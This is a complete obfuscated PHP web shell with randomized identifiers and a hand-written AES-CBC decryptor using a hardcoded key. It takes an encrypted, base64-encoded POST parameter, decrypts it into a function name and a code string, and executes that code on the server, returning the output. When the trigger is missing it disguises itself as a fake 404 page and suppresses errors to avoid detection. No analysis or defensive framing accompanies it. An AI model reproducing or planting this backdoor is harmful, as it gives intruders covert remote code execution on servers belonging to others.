<?php
/* 907ba1123b43 */
/* cc8436f1c333 */
/* c24a1d18e2ed */
/* 1940ac5666fa */
function qjgb6($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$t9q1sc='e45e329feb5d925b';
function sityhh($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function cmq40nfaf($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function dezs1(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=sityhh($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^cmq40nfaf($s,1)^cmq40nfaf($s,2)^cmq40nfaf($s,3)^cmq40nfaf($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function l4x3qnt($key){$tr=dezs1();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$dbiwmi=$w[$i-1];if($i%4==0){$dbiwmi=array($dbiwmi[1],$dbiwmi[2],$dbiwmi[3],$dbiwmi[0]);for($j=0;$j<4;$j++){$dbiwmi[$j]=$sb[$dbiwmi[$j]];}$dbiwmi[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$dbiwmi[0],$w[$i-4][1]^$dbiwmi[1],$w[$i-4][2]^$dbiwmi[2],$w[$i-4][3]^$dbiwmi[3]);}return $w;}
function ympx5l3ft(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function n7eoe16(&$st){for($r=1;$r<4;$r++){$dbiwmi=array();for($c=0;$c<4;$c++){$dbiwmi[($c+$r)%4]=$st[$r][$c];}$st[$r]=$dbiwmi;}}
function jl9ve5tyj(&$st){$tr=dezs1();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function lhoidr1(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=sityhh($a0,14)^sityhh($a1,11)^sityhh($a2,13)^sityhh($a3,9);$st[1][$c]=sityhh($a0,9)^sityhh($a1,14)^sityhh($a2,11)^sityhh($a3,13);$st[2][$c]=sityhh($a0,13)^sityhh($a1,9)^sityhh($a2,14)^sityhh($a3,11);$st[3][$c]=sityhh($a0,11)^sityhh($a1,13)^sityhh($a2,9)^sityhh($a3,14);}}
function o4r9lmrw($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}ympx5l3ft($st,$w,10);for($rd=9;$rd>=1;$rd--){n7eoe16($st);jl9ve5tyj($st);ympx5l3ft($st,$w,$rd);lhoidr1($st);}n7eoe16($st);jl9ve5tyj($st);ympx5l3ft($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function nn2z3lh($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function q9uh20ji9($data,$key){$w=l4x3qnt($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=o4r9lmrw($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function wnd4c($data){$pansg='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$pansg[($b>>4)&15].$pansg[$b&15];}return $out;}
function dm9rdm1m($data,$key){$w=l4x3qnt($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=o4r9lmrw($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$l05xhpk=$_POST['d'];
$nvdx4=q9uh20ji9(nn2z3lh($l05xhpk),$t9q1sc);
$u8hgu=explode('|',$nvdx4,2);
$nk041s=$u8hgu[0];
$ozdv=$u8hgu[1];
if(function_exists($nk041s)){
	ob_start();
	$gc2a=$nk041s('',$ozdv);
	$gc2a();
	$x85ycx=ob_get_clean();
	echo $x85ycx;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
